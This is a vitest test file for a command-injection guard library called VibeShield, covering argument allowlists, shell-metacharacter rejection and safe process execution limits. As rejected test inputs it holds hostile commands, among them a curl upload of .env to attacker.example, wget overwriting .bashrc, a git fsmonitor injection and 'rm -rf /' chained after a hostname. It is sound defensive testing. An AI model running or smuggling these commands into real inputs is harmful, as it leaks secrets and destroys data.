import { describe, it, expect } from 'vitest';
import { readFileSync } from 'fs';
import {
  sanitizeShellInput,
  validateSafeCommand,
  buildDefaultCommandPolicies,
  DEFAULT_COMMAND_POLICIES,
  VibeShieldCommandInjectionError,
  VibeShieldCommandPolicyError,
  type CommandPolicyMap
} from '../src/core/exec/command-sanitizer.js';
import { safeExec, VibeShieldExecLimitError } from '../src/core/exec/safe-exec.js';

const PREFIX = '[VibeShield] Command Injection Protection: ';

interface VectorCase {
  name: string;
  policies: 'default' | 'custom';
  command: unknown;
  args: unknown;
  argv?: string[];
  error?: string;
}

const vectors = JSON.parse(readFileSync(new URL('../../../test-vectors/command-policy.json', import.meta.url), 'utf8')) as {
  customPolicies: Record<string, unknown>;
  invalidPolicyMaps: unknown[];
  cases: VectorCase[];
};

/** Vector files write a pattern as { pattern: "..." }; the API takes a RegExp. */
function toNative(value: unknown): unknown {
  if (Array.isArray(value)) return value.map(toNative);
  if (value !== null && typeof value === 'object') {
    const record = value as Record<string, unknown>;
    if (typeof record.pattern === 'string' && Object.keys(record).length === 1) return new RegExp(record.pattern);
    return Object.fromEntries(Object.entries(record).map(([k, v]) => [k, toNative(v)]));
  }
  return value;
}

const CUSTOM = toNative(vectors.customPolicies) as CommandPolicyMap;
// Varsayılan politika platforma göre kurulur; vektörler POSIX biçimini sabitler.
const POSIX_DEFAULTS = buildDefaultCommandPolicies(false);

// Gerçek bir süreç: testlerin çalıştığı node ikilisi, mutlak yol anahtarıyla.
const NODE = process.execPath;
const NODE_POLICY: CommandPolicyMap = {
  [NODE]: { allowedFlags: [{ flag: '-e', value: /^[^\n]+$/ }], maxArgs: 2 }
};
const runNode = (script: string, options: Record<string, unknown> = {}, policy: CommandPolicyMap = NODE_POLICY) =>
  safeExec(NODE, ['-e', script], options as never, policy);

describe('Command Injection Protection', () => {
  describe('shared vectors (test-vectors/command-policy.json)', () => {
    for (const c of vectors.cases) {
      it(c.name, () => {
        const policies = c.policies === 'default' ? POSIX_DEFAULTS : CUSTOM;
        const run = () => validateSafeCommand(c.command as string, c.args as string[], policies);
        if (c.error !== undefined) {
          let caught: unknown;
          try {
            run();
          } catch (err) {
            caught = err;
          }
          expect(caught).toBeInstanceOf(VibeShieldCommandInjectionError);
          expect((caught as Error).message).toBe(PREFIX + c.error);
        } else {
          expect(run()).toEqual(c.argv);
        }
      });
    }

    it('rejects every invalid policy map at setup', () => {
      for (const map of vectors.invalidPolicyMaps) {
        expect(() => validateSafeCommand('ping', ['example.com'], toNative(map) as CommandPolicyMap), JSON.stringify(map)).toThrow(
          VibeShieldCommandPolicyError
        );
      }
    });
  });

  describe('validateSafeCommand', () => {
    it('uses the built-in policies when no map is given', () => {
      const count = process.platform === 'win32' ? '-n' : '-c';
      expect(validateSafeCommand('ping', ['8.8.8.8'])).toEqual([count, '4', '8.8.8.8']);
      expect(validateSafeCommand('dig', ['+short', 'example.com'])).toEqual(['+short', 'example.com']);
    });

    it('ships only programs that cannot touch files or start other programs', () => {
      expect(Object.keys(DEFAULT_COMMAND_POLICIES).sort()).toEqual(['dig', 'host', 'nslookup', 'ping', 'whois']);
      for (const removed of ['curl', 'wget', 'git']) {
        expect(() => validateSafeCommand(removed, ['example.com'])).toThrow('Command is not in the allowed list.');
      }
    });

    it('uses the Windows count flag for ping on Windows', () => {
      const windows = buildDefaultCommandPolicies(true);
      expect(validateSafeCommand('ping', ['example.com'], windows)).toEqual(['-n', '4', 'example.com']);
      expect(() => validateSafeCommand('ping', ['-c', '2', 'example.com'], windows)).toThrow(VibeShieldCommandInjectionError);
    });

    it('A1: option injection that reached files and other programs is rejected', () => {
      const attempts: Array<[string, string[]]> = [
        ['git', ['config', 'core.fsmonitor', 'touch']],
        ['git', ['grep', '--no-index', '-e', 'SECRET', '.env']],
        ['curl', ['-T', '.env', 'attacker.example']],
        ['curl', ['-Kcfg']],
        ['curl', ['-o', 'index.js', 'host']],
        ['wget', ['-O', '.bashrc', 'host']],
        ['dig', ['-f', '.env']]
      ];
      for (const [command, args] of attempts) {
        expect(() => validateSafeCommand(command, args), `${command} ${args.join(' ')}`).toThrow(VibeShieldCommandInjectionError);
      }
    });

    it('rejects the old list form with an explanation', () => {
      expect(() => validateSafeCommand('my-bin', [], ['my-bin'] as never)).toThrow(VibeShieldCommandPolicyError);
      expect(() => validateSafeCommand('my-bin', [], ['my-bin'] as never)).toThrow(/every command needs an argument policy/);
    });

    it('supports a custom policy map and does not fall back to the defaults', () => {
      const custom: CommandPolicyMap = { 'my-bin': { argument: 'hostname' } };
      expect(validateSafeCommand('my-bin', ['example.com'], custom)).toEqual(['example.com']);
      expect(() => validateSafeCommand('ping', ['example.com'], custom)).toThrow(VibeShieldCommandInjectionError);
    });

    it('a /g pattern does not alternate between accepted and rejected', () => {
      const custom: CommandPolicyMap = { tool: { argument: /[a-z]+/g } };
      for (let i = 0; i < 4; i++) {
        expect(validateSafeCommand('tool', ['abc'], custom)).toEqual(['abc']);
        expect(() => validateSafeCommand('tool', ['abc1'], custom)).toThrow(VibeShieldCommandInjectionError);
      }
    });

    it('a pattern must match the whole value, whatever its anchors or alternation order', () => {
      const custom: CommandPolicyMap = { tool: { argument: /a|ab/m } };
      expect(validateSafeCommand('tool', ['ab'], custom)).toEqual(['ab']);
      expect(() => validateSafeCommand('tool', ['abc'], custom)).toThrow(VibeShieldCommandInjectionError);
      expect(() => validateSafeCommand('tool', ['xa'], custom)).toThrow(VibeShieldCommandInjectionError);
    });

    it('never echoes the submitted command or argument', () => {
      const secret = 'hunter2-secret-token';
      const messages: string[] = [];
      for (const run of [
        () => validateSafeCommand(secret, []),
        () => validateSafeCommand(`/${secret}`, []),
        () => validateSafeCommand('ping', [`${secret};`]),
        () => validateSafeCommand('ping', [`-${secret}`]),
        () => validateSafeCommand('ping', ['-c', secret, 'example.com']),
        () => sanitizeShellInput(`${secret} x`)
      ]) {
        try {
          run();
        } catch (err) {
          messages.push((err as Error).message);
        }
      }
      expect(messages).toHaveLength(6);
      for (const message of messages) expect(message).not.toContain(secret);
    });

    it('validates hostile 1 MB input in linear time', () => {
      const custom: CommandPolicyMap = { tool: { argument: 'url' }, name: { argument: 'hostname-or-ip' } };
      const inputs = ['a.'.repeat(500_000), ':'.repeat(1_000_000), '1.'.repeat(500_000), 'https://' + 'a-'.repeat(500_000), '-'.repeat(1_000_000)];
      const started = Date.now();
      for (const input of inputs) {
        expect(() => validateSafeCommand('tool', [input], custom)).toThrow(VibeShieldCommandInjectionError);
        expect(() => validateSafeCommand('name', [input], custom)).toThrow(VibeShieldCommandInjectionError);
        expect(() => sanitizeShellInput(input)).toThrow(VibeShieldCommandInjectionError);
      }
      expect(Date.now() - started).toBeLessThan(1000);
    });
  });

  describe('sanitizeShellInput', () => {
    it('accepts plain tokens', () => {
      for (const token of ['google.com', 'api.v1.domain.co.uk', 'john_doe', 'user@domain.com', '@org-pkg', 'key:value']) {
        expect(sanitizeShellInput(token)).toBe(token);
      }
    });

    // Eski test `-v` ve `--help` değerlerinin kabul edildiğini doğruluyordu (A1/E10): artık reddedilir.
    it('rejects values that would be read as options', () => {
      for (const option of ['-v', '--help', '-Kcfg', '-']) {
        expect(() => sanitizeShellInput(option)).toThrow(VibeShieldCommandInjectionError);
      }
    });

    it('rejects null bytes', () => {
      expect(() => sanitizeShellInput('google.com\0')).toThrow(VibeShieldCommandInjectionError);
      expect(() => sanitizeShellInput('google.com\0')).toThrow('Null byte injection detected.');
    });

    it('rejects shell metacharacters, whitespace and line breaks', () => {
      const bad = ['google.com; rm -rf /', 'google.com | id', '$(whoami)', '`id`', 'ping -c 1', 'google.com\nwhoami', 'google.com\twhoami', 'google.com\n', ''];
      for (const meta of ['&', '&&', '||', '<', '>', '$', '*', '?', '[', ']', '(', ')', '#', '!', '`']) bad.push(`arg${meta}`);
      for (const value of bad) {
        expect(() => sanitizeShellInput(value), JSON.stringify(value)).toThrow(VibeShieldCommandInjectionError);
      }
    });

    it('rejects non-strings with the typed error', () => {
      for (const value of [1, null, undefined, ['a'], { length: 1 }]) {
        expect(() => sanitizeShellInput(value as never)).toThrow(VibeShieldCommandInjectionError);
      }
    });
  });

  describe('safeExec (real processes)', () => {
    it('runs an allowed program and captures stdout, stderr and the exit code', async () => {
      const result = await runNode('process.stdout.write("out");process.stderr.write("err");process.exitCode=3');
      expect(result).toEqual({ stdout: 'out', stderr: 'err', code: 3 });
    });

    it('A6: endless output is cut off with a typed rejection instead of crashing the process', async () => {
      const started = Date.now();
      const error = await runNode('const b="y".repeat(65536);const w=()=>{while(process.stdout.write(b));process.stdout.once("drain",w)};w()').catch((err) => err);
      expect(error).toBeInstanceOf(VibeShieldExecLimitError);
      expect(error.limit).toBe('output');
      expect(error.message).toBe('[VibeShield] Command Execution: Command output exceeded 1048576 bytes.');
      expect(Date.now() - started).toBeLessThan(8000);
    });

    it.skipIf(process.platform === 'win32')('A6: `yes` with a custom policy rejects', async () => {
      const error = await safeExec('yes', [], {}, { yes: {} }).catch((err) => err);
      expect(error).toBeInstanceOf(VibeShieldExecLimitError);
      expect(error.limit).toBe('output');
    });

    it('counts stderr towards the same cap and honours maxOutputBytes', async () => {
      const error = await runNode('process.stdout.write("a".repeat(600));process.stderr.write("b".repeat(600))', { maxOutputBytes: 1000 }).catch(
        (err) => err
      );
      expect(error).toBeInstanceOf(VibeShieldExecLimitError);
      const ok = await runNode('process.stdout.write("a".repeat(500));process.stderr.write("b".repeat(500))', { maxOutputBytes: 1000 });
      expect(ok.stdout.length + ok.stderr.length).toBe(1000);
    });

    it('A6: a program that never exits is killed at the timeout', async () => {
      const started = Date.now();
      const error = await runNode('setInterval(()=>{},1000)', { timeoutMs: 300 }).catch((err) => err);
      expect(error).toBeInstanceOf(VibeShieldExecLimitError);
      expect(error.limit).toBe('timeout');
      expect(error.message).toBe('[VibeShield] Command Execution: Command timed out after 300 ms.');
      expect(Date.now() - started).toBeLessThan(5000);
    });

    it('uses the timeout of the policy when the caller gives none', async () => {
      const policy: CommandPolicyMap = { [NODE]: { ...NODE_POLICY[NODE], timeoutMs: 250 } };
      const error = await runNode('setInterval(()=>{},1000)', {}, policy).catch((err) => err);
      expect(error).toBeInstanceOf(VibeShieldExecLimitError);
      expect(error.message).toContain('250 ms');
    });

    it('gives the program no stdin', async () => {
      const result = await runNode('process.stdin.on("end",()=>process.stdout.write("eof"));process.stdin.resume()', { timeoutMs: 5000 });
      expect(result.stdout).toBe('eof');
    });

    it('passes a minimal environment by default and the given one otherwise', async () => {
      process.env.VIBESHIELD_TEST_SECRET = 'hunter2';
      try {
        const script = 'process.stdout.write(JSON.stringify(Object.keys(process.env)))';
        const keys = JSON.parse((await runNode(script)).stdout) as string[];
        expect(keys).not.toContain('VIBESHIELD_TEST_SECRET');
        expect(keys).not.toContain('HOME');
        expect(keys.map((k) => k.toUpperCase())).toContain('PATH');
        const custom = JSON.parse((await runNode(script, { env: { ONLY: 'this' } })).stdout) as string[];
        expect(custom).toContain('ONLY');
        expect(custom).not.toContain('VIBESHIELD_TEST_SECRET');
      } finally {
        delete process.env.VIBESHIELD_TEST_SECRET;
      }
    });

    it('never runs a shell: metacharacters reach the program as plain text', async () => {
      const result = await runNode('process.stdout.write("a;b|c$(id)`id`")');
      expect(result.stdout).toBe('a;b|c$(id)`id`');
    });

    it('P-47: rejects shell, stdio and other unsupported options with a clear error', async () => {
      for (const options of [{ shell: true }, { shell: false }, { stdio: 'inherit' }, { stdout: 'pipe' }, { detached: true }, { timeout: 5 }]) {
        const error = await runNode('1', options).catch((err) => err);
        expect(error, JSON.stringify(options)).toBeInstanceOf(VibeShieldCommandPolicyError);
      }
      await expect(runNode('1', { shell: true })).rejects.toThrow(/never runs a shell/);
      await expect(runNode('1', { stdio: 'inherit' })).rejects.toThrow(/Output is always captured/);
    });

    it('rejects invalid limits and environments at setup', async () => {
      const invalid = [
        { timeoutMs: 0 },
        { timeoutMs: -1 },
        { timeoutMs: 1.5 },
        { timeoutMs: '100' },
        { timeoutMs: Number.NaN },
        { timeoutMs: 300_001 },
        { timeoutMs: Infinity },
        { maxOutputBytes: 0 },
        { maxOutputBytes: Number.NaN },
        { maxOutputBytes: 2 ** 40 },
        { cwd: '' },
        { cwd: 5 },
        { env: 'PATH=/bin' },
        { env: { A: 1 } },
        { env: { 'A=B': 'c' } }
      ];
      for (const options of invalid) {
        const error = await runNode('1', options).catch((err) => err);
        expect(error, JSON.stringify(options)).toBeInstanceOf(VibeShieldCommandPolicyError);
      }
      for (const options of [null, 'x', []]) {
        const error = await safeExec(NODE, ['-e', '1'], options as never, NODE_POLICY).catch((err) => err);
        expect(error).toBeInstanceOf(VibeShieldCommandPolicyError);
      }
    });

    it('rejects the old list form of allowed commands', async () => {
      await expect(safeExec('yes', [], {}, ['yes'] as never)).rejects.toBeInstanceOf(VibeShieldCommandPolicyError);
    });

    it('A27: the command is not trimmed, so what is validated is what runs', async () => {
      await expect(safeExec(` ${NODE} `, ['-e', '1'], {}, NODE_POLICY)).rejects.toBeInstanceOf(VibeShieldCommandInjectionError);
      await expect(safeExec(' ping ', ['127.0.0.1'])).rejects.toBeInstanceOf(VibeShieldCommandInjectionError);
    });

    it('A27: non-string and nested arguments are a typed rejection, never a TypeError', async () => {
      for (const args of [[1], [['-e', '1']], [null], [undefined], 'x', null, undefined, { length: 1 }]) {
        const error = await safeExec(NODE, args as never, {}, NODE_POLICY).catch((err) => err);
        expect(error, JSON.stringify(args)).toBeInstanceOf(VibeShieldCommandInjectionError);
      }
      await expect(safeExec(5 as never, [])).rejects.toBeInstanceOf(VibeShieldCommandInjectionError);
    });

    it('rejects disallowed commands and arguments before spawning', async () => {
      await expect(safeExec('rm', ['-rf'])).rejects.toBeInstanceOf(VibeShieldCommandInjectionError);
      await expect(safeExec('ping', ['8.8.8.8; rm'])).rejects.toBeInstanceOf(VibeShieldCommandInjectionError);
      await expect(safeExec('ping', ['-f', '8.8.8.8'])).rejects.toBeInstanceOf(VibeShieldCommandInjectionError);
      await expect(safeExec('git', ['config', 'core.fsmonitor', 'touch'])).rejects.toBeInstanceOf(VibeShieldCommandInjectionError);
    });

    it('rejects (does not hang or throw) when the program does not exist', async () => {
      const error = await safeExec('vibeshield-no-such-program', [], {}, { 'vibeshield-no-such-program': {} }).catch((err) => err);
      expect(error).toBeInstanceOf(Error);
      expect((error as NodeJS.ErrnoException).code).toBe('ENOENT');
    });

    it.skipIf(process.platform === 'win32')('a descendant that keeps the pipe open does not hang the caller', async () => {
      const script = 'require("child_process").spawn(process.execPath,["-e","setTimeout(()=>{},5000)"],{stdio:"inherit"});setInterval(()=>{},1000)';
      const started = Date.now();
      const error = await runNode(script, { timeoutMs: 500 }).catch((err) => err);
      expect(error).toBeInstanceOf(VibeShieldExecLimitError);
      expect(Date.now() - started).toBeLessThan(4000);
    });

    it.skipIf(process.platform === 'win32')('reports code null when the program is ended by a signal', async () => {
      const result = await runNode('process.kill(process.pid,"SIGTERM")');
      expect(result.code).toBeNull();
    });

    it('decodes output as UTF-8', async () => {
      const result = await runNode('process.stdout.write(Buffer.from([0xc3,0xa9,0xff]))');
      expect(result.stdout).toBe('é�');
    });
  });
});
